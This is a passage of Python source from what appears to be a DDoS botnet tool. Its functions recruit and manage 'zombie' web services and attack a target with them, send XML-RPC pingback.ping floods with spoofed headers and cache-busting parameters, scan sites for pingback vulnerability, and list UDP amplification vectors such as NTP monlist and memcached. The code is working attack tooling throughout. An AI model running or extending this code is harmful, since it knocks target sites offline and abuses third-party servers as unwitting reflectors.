                    self.droids_hit = self.droids_hit + 1 # add hit to droids stats
                except Exception:
                    print("[Info] [Droids] " + name_droid + " -> FAILED (cannot connect!)")
                    self.droids_fail = self.droids_fail + 1 # add fail to droids stats
                    if not self.options.disablepurge:
                        self.discard_droids.append(droid)
                        self.num_discard_droids = self.num_discard_droids + 1
            else:
                print("[Info] [Droids] " + str(droid) + " -> FAILED (invalid droid!)")
                self.droids_fail = self.droids_fail + 1 # add fail to droids stats
                if not self.options.disablepurge:
                    self.discard_droids.append(droid)
                    self.num_discard_droids = self.num_discard_droids + 1
            if self.options.verbose:
                if name_droid:
                    print("[Info] [AI] [Droids] "+str(name_droid)+" is returning...")
                else:
                    print("[Info] [AI] [Droids] "+str(droid)+" is returning...")

        if self.options.disablerpcs and self.options.disableucavs:
            self.extra_zombies_lock = False # [ARMY] have finished

    def extract_droids(self):
        # extract droids from file [I/O delegated to core.roster; same messages]
        try:
            with open(self.droids_file):
                pass
        except FileNotFoundError:
            print("[Info] [AI] [Control] Cannot found [Droids] from: 'botnet/droids.txt' -> [Discarding!]")
            return
        except OSError:
            print("[Info] [AI] [Control] Cannot open [Droids] from: 'botnet/droids.txt' -> [Discarding!]")
            return
        droids = _roster.read_entries(self.droids_file)
        if not droids:
            print("[Info] [AI] [Control] Cannot retrieve [Droids] from: 'botnet/droids.txt' -> [Discarding!]")
            self.options.disabledroids = True
            return
        return droids

    def discarding_rpcs(self, rpc, rpcs):
        if rpc in self.discard_rpcs:
            rpcs.remove(rpc)
            if self.options.verbose:
                print(("[Info] [AI] [Control] [X-RPCs] "+str(rpc)+" is not working! -> [Discarding!]"))
        return rpcs

    def send_rpcs(self, rpcs):
        # extract vulnerable XML-RPC pingback services and perform requests against target
        time.sleep(4) # aiming (multi-threading flow time compensation)
        if not self.options.disablepurge:
            if not rpcs: # return when not any working
                self.options.disablerpcs = True
                return
        target = self.options.target
        options = self.options
        def random_key(length):
            key = ''
            for i in range(length):
                key += random.choice(string.ascii_lowercase + string.ascii_uppercase + string.digits)
            return key
        shuffle(rpcs) # shuffle rpcs
        if not self.options.disablepurge:
            for rpc in rpcs:
                if not rpc.startswith('http'): # discarded inmediately
                    if not self.options.disablepurge:
                        self.discard_rpcs.append(rpc)
                        self.num_discard_rpcs = self.num_discard_rpcs + 1
                    self.rpcs_fail = self.rpcs_fail + 1 # add rpc fail to stats
                rpcs = self.discarding_rpcs(rpc, rpcs) # check if rpc is failing for autobalance army
        if not self.options.disablepurge:
            if not rpcs: # return when not any working
                self.options.disablerpcs = True
                return
        shuffle(rpcs) # shuffle rpcs order, each discarding check :-)
        for rpc in rpcs:
            t = urlparse(rpc)
            name_rpc = t.netloc
            if name_rpc == "":
                name_rpc = rpc
            print("[Info] [X-RPCs] Attacking from: " + name_rpc)
            self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
            headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
            key = random_key(8) # generate random value page to bypass cache
            rpc_page = "?" + str(key)
            key = random_key(6) # re-generate random value id to bypass cache
            rpc_id = "=" + str(key)
            target_place = target + rpc_page + rpc_id # random place to bypass cache (ex: www.target.com?U7OvBdp1=4lMcNj)
            if "/xmlrpc.php" in rpc:
                rpc_place = rpc.replace("xmlrpc.php", "")
                rpc_exploit = "<methodCall><methodName>pingback.ping</methodName><params><param><value><string>"+target_place+"</string></value></param><param><value><string>"+rpc_place+"</string></value></param></params></methodCall>"
                try:
                    if options.proxy: # set proxy
                        self.proxy_transport(options.proxy)
                    if self.options.timeout: # set timeout
                        try:
                            rpc_timeout = int(self.options.timeout)
                        except:
                            rpc_timeout = 5 
                    else:
                        rpc_timeout = 5 
                    if rpc_timeout < 1:
                        rpc_timeout = 5 
                    req = urllib.request.Request(rpc, rpc_exploit.encode('utf-8'), headers)
                    target_reply = urllib.request.urlopen(req, context=self.ctx, timeout=rpc_timeout).read() # was: discarded, but --verbose printed it (NameError)
                    self.rpcs_hit = self.rpcs_hit + 1 # add rpc hit to stats
                    if self.options.verbose:
                        print("[Info] [X-RPCs] Reply:", target_reply)
                except:
                    print("[Info] [X-RPCs] " + name_rpc + " -> FAILED (cannot connect!)")
                    self.rpcs_fail = self.rpcs_fail + 1 # add rpc fail to stats
                    if not self.options.disablepurge:
                        self.discard_rpcs.append(rpc)
                        self.num_discard_rpcs = self.num_discard_rpcs + 1
            else:
                print("[Info] [X-RPCs] " + name_rpc + " -> FAILED (invalid X-RPC!)")
                self.rpcs_fail = self.rpcs_fail + 1 # add rpc fail to stats
                if not self.options.disablepurge:
                    self.discard_rpcs.append(rpc)
                    self.num_discard_rpcs = self.num_discard_rpcs + 1
            if self.options.verbose:
                print("[Info] [AI] [X-RPCs] "+str(name_rpc)+" is returning...")
        if self.options.disableucavs:
            self.extra_zombies_lock = False # [ARMY] have finished

    def extract_rpcs(self):
        # extract x-rpcs from file [I/O delegated to core.roster; same messages]
        try:
            with open(self.rpcs_file):
                pass
        except FileNotFoundError:
            print("[Info] [AI] [Control] Cannot found [X-RPCs] from: 'botnet/rpcs.txt' [Discarding!]")
            return
        except OSError:
            print("[Info] [AI] [Control] Cannot open [X-RPCs] from: 'botnet/rpcs.txt' -> [Discarding!]")
            return
        rpcs = _roster.read_entries(self.rpcs_file)
        if not rpcs:
            print("[Info] [AI] [Control] Cannot retrieve [X-RPCs] from: 'botnet/rpcs.txt' -> [Discarding!]")
            self.options.disablerpcs = True
            return
        return rpcs

    def extract_ntps(self):
        # extract ntps from file [I/O delegated to core.roster; same messages]
        try:
            with open(self.ntps_file):
                pass
        except FileNotFoundError:
            print("[Info] [AI] [Control] Cannot found [NTPs] from: 'botnet/ntp.txt' [Discarding!]")
            return
        except OSError:
            print("[Info] [AI] [Control] Cannot open [NTPs] from: 'botnet/ntp.txt' -> [Discarding!]")
            return
        ntps = _roster.read_entries(self.ntps_file)
        if not ntps:
            print("[Info] [AI] [Control] Cannot retrieve [NTPs] from: 'botnet/ntp.txt' -> [Discarding!]")
            return
        return ntps

    def extract_dnss(self):
        # extract dnss from file [I/O delegated to core.roster; same messages]
        try:
            with open(self.dnss_file):
                pass
        except FileNotFoundError:
            print("[Info] [AI] [Control] Cannot found [DNSs] from: 'botnet/dns.txt' [Discarding!]")
            return
        except OSError:
            print("[Info] [AI] [Control] Cannot open [DNSs] from: 'botnet/dns.txt' -> [Discarding!]")
            return
        dnss = _roster.read_entries(self.dnss_file)
        if not dnss:
            print("[Info] [AI] [Control] Cannot retrieve [DNSs] from: 'botnet/dns.txt' -> [Discarding!]")
            return
        return dnss

    def extract_snmps(self):
        # extract snmps from file [I/O delegated to core.roster; same messages]
        try:
            with open(self.snmps_file):
                pass
        except FileNotFoundError:
            print("[Info] [AI] [Control] Cannot found [SNMPs] from: 'botnet/snmp.txt' [Discarding!]")
            return
        except OSError:
            print("[Info] [AI] [Control] Cannot open [SNMPs] from: 'botnet/snmp.txt' -> [Discarding!]")
            return
        snmps = _roster.read_entries(self.snmps_file)
        if not snmps:
            print("[Info] [AI] [Control] Cannot retrieve [SNMPs] from: 'botnet/snmp.txt' -> [Discarding!]")
            return
        return snmps

    def extract_zombies(self):
        # extract zombies from file [I/O delegated to core.roster; same messages]
        options = self.options
        path = self._botnet_list_path(options.test) if options.test else self.zombies_file
        if options.test and not self._is_botnet_list(options.test):
            print("\n[Error] [AI] [Control] -t only accepts botnet/*.txt files -> [Aborting!]\n")
            return
        try:
            with open(path):
                pass
        except FileNotFoundError:
            print("\n[Error] [AI] [Control] Cannot found [Zombies] from: 'botnet/zombies.txt' -> [Aborting!]\n")
            return
        except OSError:
            if options.test:
                print("\n[Error [AI] [Control] Cannot open [Zombies] from: 'botnet/zombies.txt' -> [Aborting!]\n") # [missing bracket kept: legacy message]
            else:
                print("\n[Error] [AI] [Control] Cannot open [Zombies] from: 'botnet/zombies.txt' -> [Aborting!]\n")
            return
        zombies = _roster.read_entries(path)
        if not zombies:
            if options.test:
                print("\n[Error] [AI] [Control] Cannot retrieve [Zombies] from: 'botnet/zombies.txt' -> [Aborting!]\n")
            else:
                print("\n[Error] [AI] You haven't [Zombies] to be extracted from: 'botnet/zombies.txt' -> [Aborting!]\n")
            return
        return zombies

    def _botnet_list_path(self, path):
        """Normalize a -t value to the path it names inside botnet/.

        H4 made -t refuse anything that was not a bare basename, which also
        refused its own documented form ('botnet/zombies.txt') and left the
        bare form resolving against the *current* directory (i.e. only working
        with cwd=botnet/). Both forms name a botnet/ file; anything else
        (absolute paths, '..', other directories) is still refused.
        """
        name = os.path.basename(str(path).replace('\\', '/'))
        return os.path.join('botnet', name)

    def _is_botnet_list(self, path):
        """True when *path* names one of our own botnet/*.txt files.

        H4: -t/--test-all used to accept any path and later REWROTE it, so
        '-t /etc/passwd' both read and replaced arbitrary files. Both the
        documented 'botnet/name.txt' and the bare 'name.txt' are accepted now
        (the bare form was the only one left by H4, and it resolved against the
        current directory, so the flag only worked from inside botnet/).

        This is only a sanity filter: the *containment* comes from
        _botnet_list_path(), which forces the botnet/ prefix.
        """
        if not isinstance(path, str):
            return False
        name = os.path.basename(str(path).replace('\\', '/'))
        if not name or name.startswith('.'):
            return False
        return name.lower().endswith('.txt')

    def extract_target_list(self):
        options = self.options
        try:
            f = open(options.target_list)
            targets = f.readlines()
            targets = [ target.replace('\n','') for target in targets ]
            f.close()
            if not targets:
                print("\n[Error] [AI] [Control] Cannot retrieve [Targets] from: '"+options.target_list+"' -> [Aborting!]\n")
                return
            else:
                return targets
        except:
            if os.path.exists(options.target_list) == True:
                print("\n[Error] [AI] [Control] Cannot found [Targets] from: '"+options.target_list+"' -> [Aborting!]\n")
                return #sys.exit(2)
            else:
                print("\n[Error] [AI] [Control] Cannot open [Targets] from: '"+options.target_list+"' -> [Aborting!]\n")
                return #sys.exit(2)

    def update_zombies(self, zombies_ready):
        # update zombies on file [I/O delegated to core.roster; 3 write modes kept]
        options = self.options
        if options.attackme: # re-write list, flattened alien-verified zombies
            _flat = []
            for zombie in self.doll.real_zombies: # add only alien verified zombies
                for x in zombie:
                    _flat.append(str(x))
            if _roster.write_entries(self.zombies_file, _flat) < 0:
                print("[Error] [AI] [Zombies] Could not re-write: '" + self.zombies_file + "' -> [Aborting!]\n")
        if options.test or options.testall: # re-write list only with zombies ready
            if not options.test:
                options.test = self.zombies_file
            if not self._is_botnet_list(options.test):  # H4: never rewrite an operator path
                print("[Error] [AI] [Zombies] Refusing to write '" + str(options.test) + "' (not a botnet/*.txt file)\n")
                return
            _test_path = self._botnet_list_path(options.test)
            if _roster.write_entries(_test_path, zombies_ready) < 0:
                print("[Error] [AI] [Zombies] Could not re-write: '" + str(_test_path) + "' -> [Aborting!]\n")
        if options.search or options.dorks or options.autosearch or options.download or options.download_nodes: # append only new zombies to list (dorking supported)
            _new_n, _new = _roster.append_entries(self.zombies_file, zombies_ready)
            if _new_n > 0:
                if options.download or options.download_nodes:
                    self.trans_zombies = self.trans_zombies + _new_n # update trans stats only with new zombies (blackhole)
                else:
                    self.scanned_zombies = self.scanned_zombies + _new_n # update scanner stats only with new zombies (dorking)

    def update_aliens(self, aliens_ready):
        # update aliens on file [I/O delegated to core.roster; append = merge, no dupes]
        options = self.options
        if options.download or options.download_nodes: # append only new aliens to list
            _new_n, _new = _roster.append_entries(self.aliens_file, aliens_ready)
            self.trans_zombies = self.trans_zombies + _new_n # update trans stats only with new zombies (blackhole)

    def update_droids(self, droids_ready):
        # update droids on file [I/O delegated to core.roster; append = merge, no dupes]
        options = self.options
        if options.download or options.download_nodes: # append only new droids to list
            _new_n, _new = _roster.append_entries(self.droids_file, droids_ready)
            self.trans_zombies = self.trans_zombies + _new_n # update trans stats only with new zombies (blackhole)

    def update_ucavs(self, ucavs_ready):
        # update ucavs on file [I/O delegated to core.roster; append = merge, no dupes]
        options = self.options
        if options.download or options.download_nodes: # append only new ucavs to list
            _new_n, _new = _roster.append_entries(self.ucavs_file, ucavs_ready)
            self.trans_zombies = self.trans_zombies + _new_n # update trans stats only with new zombies (blackhole)

    def update_rpcs(self, rpcs_ready):
        # update rpcs on file [I/O delegated to core.roster; 2 legacy modes kept]
        options = self.options
        if options.testrpc or options.testall: # re-write list only with rpcs verified by pingback [restored: was silently dropped]
            _n = _roster.write_entries(self.rpcs_file, rpcs_ready)
            if _n < 0:
                print("[Error] [AI] [X-RPCs] Could not re-write: '" + self.rpcs_file + "' -> [Aborting!]\n")
        if options.download or options.download_nodes: # append only new rpcs to list
            _new_n, _new = _roster.append_entries(self.rpcs_file, rpcs_ready)
            self.trans_zombies = self.trans_zombies + _new_n # update trans stats only with new zombies (blackhole)

    def update_dnss(self, dnss_ready):
        # update dnss on file [I/O delegated to core.roster; append = merge, no dupes]
        options = self.options
        if options.download or options.download_nodes: # append only new dnss to list
            _new_n, _new = _roster.append_entries(self.dnss_file, dnss_ready)
            self.trans_zombies = self.trans_zombies + _new_n # update trans stats only with new zombies (blackhole)

    def update_ntps(self, ntps_ready):
        # update ntps on file [I/O delegated to core.roster; append = merge, no dupes]
        options = self.options
        if options.download or options.download_nodes: # append only new ntps to list
            _new_n, _new = _roster.append_entries(self.ntps_file, ntps_ready)
            self.trans_zombies = self.trans_zombies + _new_n # update trans stats only with new zombies (blackhole)

    def update_snmps(self, snmps_ready):
        # update snmps on file [I/O delegated to core.roster; append = merge, no dupes]
        options = self.options
        if options.download or options.download_nodes: # append only new snmps to list
            _new_n, _new = _roster.append_entries(self.snmps_file, snmps_ready)
            self.trans_zombies = self.trans_zombies + _new_n # update trans stats only with new zombies (blackhole)

    def search_rpc(self, rpc_host):
        options = self.options
        rpc_vulnerable = False
        rpc_pingback_url = False
        self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
        headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
        try:
            if self.options.testall: # testing_all
                if options.proxy: # set proxy
                    self.proxy_transport(options.proxy)
                req = urllib.request.Request(rpc_host, None, headers)
                rpc_code = urllib.request.urlopen(req, context=self.ctx).read().decode('utf-8')
                rpc_links = re.findall('"((http|ftp)s?://.*?)"', rpc_code)
                for link in rpc_links:
                    if 'xmlrpc.php' in link[0] and not "rsd" in link[0]: # extract rpc server url (discarding 'rsd' url)
                        rpc_pingback_url = link[0]
                        rpc_vulnerable = True
                        break # found it!
                    else: # not any XML-RPC discovering methods are working
                        rpc_pingback_url = rpc_host + "/xmlrpc.php"
                        rpc_vulnerable = False
            else:
                if rpc_host.startswith("http://"):
                    rpc_host = rpc_host.replace("http://", "")
                if rpc_host.startswith("https://"):
                    rpc_host = rpc_host.replace("https://", "")
                rpc_host = urlparse(rpc_host)
                rpc_path = rpc_host.path.replace("\r", "")
                self.head = True # send HTTP HEAD request searching for: X-Pingback
                reply = self.connect_zombie(rpc_path)
                self.head = False
                if "X-Pingback" in reply: # discovering pingback-enabled resources
                    m = re.search('X-Pingback: (.+?)\n', reply) # regex magics
                    rpc_pingback_url = m.group(1) # extract rpc server url
                    rpc_vulnerable = True
                else: # not X-Pingback on HTTP Headers (search for <link rel="pingback"... on HTML/XHTML code)
                    if options.proxy: # set proxy
                        self.proxy_transport(options.proxy)
                    req_rpc = urllib.request.Request(rpc_host, None, headers)
                    req_rpc.get_method = lambda : 'GET'
                    rpc_code = urllib.request.urlopen(req_rpc, context=self.ctx).read().decode('utf-8')
                    rpc_links = re.findall('"((http|ftp)s?://.*?)"', rpc_code)
                    for link in rpc_links:
                        if 'xmlrpc.php' in link[0] and not "rsd" in link[0]: # extract rpc server url (discarding 'rsd' url)
                            rpc_pingback_url = link[0]
                            rpc_vulnerable = True
                            break # found it!
                        else: # not any XML-RPC discovering methods are working
                            rpc_pingback_url = rpc_host + "/xmlrpc.php"
                            rpc_vulnerable = False
        except: # something wrong discovering XML-RPC Pingback
            pass
        return rpc_vulnerable, rpc_pingback_url

    def testing_offline(self):
        # check for zombies offline
        print ("\n[Info] [AI] Checking (sending HTTP HEAD requests) for [Zombies] offline...\n")
        print('='*35)
        zombies_online = 0
        zombies_offline = 0
        zombies = self.extract_zombies()
        rpcs = self.extract_rpcs()
        aliens = self.extract_aliens()
        droids = self.extract_droids()
        ucavs = self.extract_ucavs()
        try:
            botnet = zombies + rpcs + aliens + droids + ucavs
        except:
            return
        discarded = [] # for discarded zombies
        if not botnet:
            return
        self.head = True
        for zombie in botnet:
            zombie = str(zombie)
            if zombie in zombies: # set zombie type (this way because cannot be same zombie with different type)
                zombie_type = 'Zombie'
            elif zombie in rpcs:
                zombie_type = 'XML-RPC'
            elif zombie in aliens:
                zombie_type = 'Alien'
            elif zombie in droids:
                zombie_type = 'Droid'
            elif zombie in ucavs:
                zombie_type = 'UCAV'
            t = urlparse(zombie)
            name_zombie = t.netloc
            if name_zombie == "":
                name_zombie = zombie
            if zombie_type == 'Alien': # [Aliens] are made with keyword ;$POST;
                sep = ';$POST;'
                zombie = zombie.split(sep, 1)[0]
            try:
                reply = str(self.connect_zombie(zombie))
            except:
                reply = None
            if reply:
                if reply == "200" or reply == "301" or reply == "302":
                    status = "ONLINE! -> [OK!]"
                else:
                    status = "ONLINE! -> [BUT replying an INVALID HTTP CODE]"
                zombies_online = zombies_online + 1
            else:
                status = "NOT Working!"
                zombies_offline = zombies_offline + 1
            print("\nName:", name_zombie)
            print("Type: [", zombie_type, "]")
            print("Vector:", zombie)
            print("HTTP Code: [", reply, "]")
            print("STATUS:", status)
            print('-'*21)
            if status == "NOT Working!": # add to discarded zombies
                if zombie not in discarded:
                    discarded.append(zombie)
        print("\n" + '='*52)
        print("\n+ Total Botnet:", len(botnet))
        print("\n" + '-'*25 + "\n")
        print("  - ONLINE:", zombies_online)
        print("  - OFFLINE:", zombies_offline, "\n")
        print('='*52 + '\n')
        self.head = False
        if zombies_offline > 0:
            if not self.options.forceyes:
                test_reply = input("[AI] Do you want to update your army? (Y/n)\n")
                print('-'*25 + "\n")
            else:
                test_reply = "Y"
            if test_reply == "n" or test_reply == "N":
                print("[AI] "+self.exit_msg+"\n")
                return
            else:
                disc_zombies = self.discard_zombies(discarded) # discard zombies (remove from files)
                print('='*52)
                print("\n  - DISCARDED:", disc_zombies)
                new_botnet = int(len(botnet) - disc_zombies)
                print("\n+ New Total Botnet:", str(new_botnet), "\n")
                print('='*52 + '\n')
        else:
            print("[Info] [AI] [Control] ALL checked [Zombies] are ONLINE! -> [Exiting!]\n")

    def _hint_web_roster(self, path, label):
        """Tell the operator how to fill a web roster that is still placeholders.

        The web layers (zombies/aliens/droids/rpcs/ucavs) are the only ones a
        REFUSED roster leaves the operator guessing about: they are filled by
        dorking, which is the one thing the placeholder text does not say.
        """
        from core._botnet import load_botnet_file, guidance_for
        entries, empty, all_placeholder = load_botnet_file(path)
        if empty or not entries or not all_placeholder:
            return
        name = os.path.basename(path)
        print("[Info] [AI] [" + label + "] botnet/" + name + " still holds placeholders only -> [Skipping]")
        hint = guidance_for(path, "open-redirect")
        if hint:
            print("[Info] [AI] [" + label + "] To fill botnet/" + name + ": " + hint)

    def send_extra_zombies(self):
        from core._botnet import is_placeholder as _is_ph
        def _real(lst):
            if not lst:
                return None
            r = [x for x in lst if not _is_ph(x)]
            return r if r else None
        # check for extra zombies: aliens, droids, rpcs, ucavs... and start attacking with them
        if not self.options.disablealiens and not self.options.attackme: # different layers requests -> pure web abuse
            if self.options.verbose:
                print("[Info] [AI] [Control] Deploying [Aliens] with heavy 'laser-cannon' weapons...")
            aliens = _real(self.extract_aliens()) # FLAT list of urls (was: [ _real(...) ])
            if not aliens:
                self.options.disablealiens = True
                self.total_aliens = 0 # not any invoked
                # nothing was launched for this layer, so nothing will ever clear
                # the round lock: injection() would wait for the [ARMY] forever
                self.extra_zombies_lock = False
                # say how to fill it instead of just "not any invoked"
                self._hint_web_roster(self.aliens_file, "ALIENS")
            else:
                self.total_aliens = len(aliens)
                # the extra [...] wrapped the roster, so send_aliens() iterated
                # a list-of-list and died on its first element
                threading.Thread(target=self.send_aliens, args=(aliens,)).start()
        else:
            self.options.disablealiens = True
            self.total_aliens = 0 # not any alien invoked
        if not self.options.disabledroids and not self.options.attackme: # GET (with parameter required) requests
            if self.options.verbose:
                print("[Info] [AI] [Control] Deploying [Droids] with light 'laser-cannon' weapons...")
            droids = _real(self.extract_droids()) # FLAT list of urls (was: [ _real(...) ])
            if not droids:
                self.options.disabledroids = True
                self.total_droids = 0 # not any invoked
                # nothing was launched for this layer, so nothing will ever clear
                # the round lock: injection() would wait for the [ARMY] forever
                self.extra_zombies_lock = False
                # say how to fill it instead of just "not any invoked"
                self._hint_web_roster(self.droids_file, "DROIDS")
            else:
                self.total_droids = len(droids)
                # the extra [...] wrapped the roster, so send_droids() iterated
                # a list-of-list and died on its first element
                threading.Thread(target=self.send_droids, args=(droids,)).start()
        else:
            self.options.disabledroids = True
            self.total_droids = 0 # not any droid invoked
        if not self.options.disablerpcs and not self.options.attackme: # exploit XML-RPC pingback vulnerability
            if self.options.verbose:
                print("[Info] [AI] [Control] Deploying [X-RPCs] with 'plasma cannon' weapons...")
            rpcs = _real(self.extract_rpcs()) # FLAT list of urls (was: [ _real(...) ])
            if not rpcs:
                self.options.disablerpcs = True
                self.total_rpcs = 0 # not any invoked
                # nothing was launched for this layer, so nothing will ever clear
                # the round lock: injection() would wait for the [ARMY] forever
                self.extra_zombies_lock = False
                # say how to fill it instead of just "not any invoked"
                self._hint_web_roster(self.rpcs_file, "X-RPCs")
            else:
                self.total_rpcs = len(rpcs)
                # the extra [...] wrapped the roster, so send_rpcs() iterated
                # a list-of-list and died on its first element
                threading.Thread(target=self.send_rpcs, args=(rpcs,)).start()
        else:
            self.options.disablerpcs = True
            self.total_rpcs = 0 # not any rpcs invoked
        if not self.options.disableucavs and not self.options.attackme: # perform an external 'Is target up?' round check
            if self.options.verbose:
                print("[Info] [AI] [Control] Deploying [UCAVs] with 'heat-beam' weapons and 'status check' scanners...")
            ucavs = _real(self.extract_ucavs()) # FLAT list of urls (was: [ _real(...) ])
            if not ucavs:
                self.options.disableucavs = True
                self.total_ucavs = 0 # not any invoked
                # nothing was launched for this layer, so nothing will ever clear
                # the round lock: injection() would wait for the [ARMY] forever
                self.extra_zombies_lock = False
                # say how to fill it instead of just "not any invoked"
                self._hint_web_roster(self.ucavs_file, "UCAVs")
            else:
                self.total_ucavs = len(ucavs)
                # the extra [...] wrapped the roster, so send_ucavs() iterated
                # a list-of-list and died on its first element
                threading.Thread(target=self.send_ucavs, args=(ucavs,)).start()
        else:
            self.options.disableucavs = True
            self.total_ucavs = 0 # not any ucavs invoked

    def abandoning_zombies(self):
        if self.options.expire: # set timing for purge
            try:
                timing = int(self.options.expire)
            except:
                timing = self.expire_timing # default timing for purge
        else:
            timing = self.expire_timing # default timing for purge
        if timing < 1:
            timing = self.expire_timing # default timing for purge
        zombies_arrival_timing = timing # timing = trying to control round time for threading flow
        zombies_lock = 0
        if self.options.verbose:
            print("[Info] [AI] [Control] Setting ["+str(zombies_arrival_timing)+"] per round for [Zombies] to return...")
        while self.herd.no_more_zombies() == False: # abandoning -controller- zombies
            zombies_lock = zombies_lock + 1
            if zombies_lock > zombies_arrival_timing: # execute main abandoning routine!
                if self.options.verbose:
                    print("\n[Info] [AI] [Control] Return time set [~"+str(zombies_arrival_timing)+"] for [Zombies] is over! -> [Expiring!]")
                break
            else:
                time.sleep(1)

    def discard_zombies(self, discarded):
        disc_zombies = 0
        if self.options.testoffline:
            zombies_list = [self.zombies_file, self.aliens_file, self.droids_file, self.ucavs_file, self.rpcs_file]
        else:
            zombies_list = [self.zombies_file]
            if not self.options.disablealiens: # add aliens
                zombies_list.append(self.aliens_file)
            if not self.options.disabledroids: # add droids
                zombies_list.append(self.droids_file)
            if not self.options.disablerpcs: # add rpcs
                zombies_list.append(self.rpcs_file)
            if not self.options.disableucavs: # add ucavs
                zombies_list.append(self.ucavs_file)
        for l in zombies_list:
            f = open(l, "r+")
            d = f.readlines()
            f.close()
            f = open(l, "w")
            disc_zombies = self.remove_discarded_zombies(f, d, discarded, disc_zombies)
            f.close()
        return disc_zombies

    def remove_discarded_zombies(self, f, d, discarded, disc_zombies):
        m = []
        _dead = set(str(z).strip() for z in (discarded or []))  # discardzombies carries bare URLs
        for zombie in d:
           if str(zombie).strip() not in _dead:  # was: `zombie not in discarded == True`
               m.append(zombie) # save it          # (chained comparison: ALWAYS False -> wiped the whole roster)
           else:
               disc_zombies = disc_zombies + 1
        if not m:
            fname = os.path.basename(f.name)
            _ph = {
                'zombies.txt':  '<TBD:dork-page.php?url=>',
                'aliens.txt':   '<TBD:dork-POST-open-redirect>',
                'droids.txt':   '<TBD:dork-validator?uri=>',
                'ucavs.txt':    '<TBD:url-checker-service>',
                'rpcs.txt':     '<TBD:dork-xmlrpc.php>',
                'ntp.txt':      '<TBD:scan-udp-123-monlist>',
                'dns.txt':      '<TBD:open-resolver-udp-53>',
                'snmp.txt':     '<TBD:scan-udp-161-public>',
                'memcached.txt':'<TBD:scan-udp-11211>',
                'chargen.txt':  '<TBD:scan-udp-19>',
                'cldap.txt':    '<TBD:scan-udp-389>',
                'ssdp.txt':     '<TBD:scan-udp-1900>',
                'qotd.txt':     '<TBD:scan-udp-17>',
                'tftp.txt':     '<TBD:scan-udp-69>',
                'wsdisco.txt':  '<TBD:scan-udp-3702>',
                'coap.txt':     '<TBD:scan-udp-5683>',
                'mssql.txt':    '<TBD:scan-udp-1434>',
                'arms.txt':     '<TBD:scan-udp-3283>',
                'plex.txt':     '<TBD:scan-udp-32414>',
                'netbios.txt':  '<TBD:scan-udp-137>',
                'ripv1.txt':    '<TBD:scan-udp-520>',
                'middlebox.txt':'<TBD:scan-tcp-80-middlebox>',
            }.get(fname, '<TBD:populate>')
            f.write(_ph + os.linesep)
        else:
            for z in m:
                f.write(z+os.linesep)
        return disc_zombies

    def parse_url_encoding(self, target):
        if not target.startswith("http"):
            target = "http://" + target
        t = urlparse(target)
        # the host may be an IDN or carry a port: keep ':' safe, or every
        # 'host:port' target became an unresolvable 'host%3Aport'
        host = urllib.parse.quote(t.netloc.encode('utf-8'), safe=':')
        # encode each path component, not the separators: quote() over the whole
        # path escaped '/' and '?' too, so 'http://h/a/b?x=1' came back as
        # 'http://h%2Fa%2Fb%3Fx%3D1'
        path = "/".join(urllib.parse.quote(part, safe="")
                        for part in urllib.parse.unquote(t.path).split("/"))
        # '=' and '&' separate parameters: they must survive the round-trip
        query = urllib.parse.quote(t.query, safe="=&")
        if query:
            target = t.scheme + "://" + host + path + "?" + query
        else:
            target = t.scheme + "://" + host + path
        return target

    def testing_rpcs(self, rpcs):
        # discover/test XML-RPC Pingback vulnerabilities on webapps (Wordpress, Drupal, PostNuke, b2evolution, 
        # Xoops, PHPGroupWare, TikiWiki, etc...) and update list
        options = self.options
        if self.options.testall: #testing_all
            print('='*51)
        print ("Are 'plasma' reflectors ready? :-) (XML-RPC 'Pingback' Vulnerability Check):")
        print('='*51)
        num_active_rpcs = 0
        num_failed_rpcs = 0
        rpcs_ready = []
        print("Trying:", len(rpcs))
        print('-'*21)
        for rpc in rpcs:
            self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
            headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
            if rpc.startswith("http://") or rpc.startswith("https://"):
                print("[Info] [X-RPCs] Exploiting 'X-Pingback' at:", rpc)
                rpc_host = rpc.replace("/xmlrpc.php", "")
                rpc_vulnerable, rpc_pingback_url = self.search_rpc(rpc_host)
                if rpc_vulnerable == True: # discover XML-RPC system.listMethods allowed
                    rpc_methods = "<methodCall><methodName>system.listMethods</methodName><params></params></methodCall>"
                    try:
                        if options.proxy: # set proxy
                            self.proxy_transport(options.proxy)
                        try:
                            req = urllib.request.Request(rpc_pingback_url, rpc_methods.encode('utf-8'), headers)
                            target_reply = urllib.request.urlopen(req, context=self.ctx).read().decode('utf-8')
                        except:
                            if DEBUG == True:
                                traceback.print_exc()
                        if self.options.verbose:
                            print("[Info] [X-RPCs] Reply:", target_reply)
                        if "pingback.ping" in target_reply: # XML-RPC pingback.ping method is allowed!
                            print("[Info] [AI] -> [VULNERABLE!]")
                            rpcs_ready.append(rpc_pingback_url) # save XML-RPC path as RPC zombie
                            num_active_rpcs = num_active_rpcs + 1 # add fail to rpcs stats
                        else:
                            print("[Info] [AI] -> [NOT vulnerable...]")
                            num_failed_rpcs = num_failed_rpcs + 1 # add fail to rpcs stats
                    except:
                        print("[Info] [AI] -> [NOT vulnerable...]")
                        num_failed_rpcs = num_failed_rpcs + 1 # add fail to rpcs stats
                else:
                    print("[Info] [AI] -> [NOT vulnerable...]")
                    num_failed_rpcs = num_failed_rpcs + 1 # add fail to rpcs stats
            print('-'*21)
        print('='*18)
        print("OK:", num_active_rpcs, "Fail:", num_failed_rpcs)
        print('='*18)
        if self.options.testall: # testing_all
            return rpcs_ready, num_active_rpcs, num_failed_rpcs
        else:
            # update 'rpcs' list
            if num_active_rpcs == 0:
                print("\n[Info] [X-RPCs] Not any vulnerable 'XML-RPC' active!\n")
                return
            else:
                if not self.options.forceyes:
                    update_reply = input("[AI] Do you want to update your army? (Y/n)")
                    print('-'*25)
                else:
                    update_reply = "Y"
                if update_reply == "n" or update_reply == "N":
                    print("[AI] "+self.exit_msg+"\n")
                    return
                else:
                    self.update_rpcs(rpcs_ready)
                    if not self.options.upload:
                        print("\n[Info] [AI] Botnet updated! -> ;-)\n")

    def testing(self, zombies):
        # test Open Redirect exploiting and show statistics
        # HTTP HEAD check
        army = 0
        print ("Are 'they' alive? :-) (HEAD Check):")
        print('='*35)
        num_active_zombies = 0
        num_failed_zombies = 0
        active_zombies = []
        print("Trying:", len(zombies))
        print('-'*21)
        for zombie in zombies:
            zombie = str(zombie)
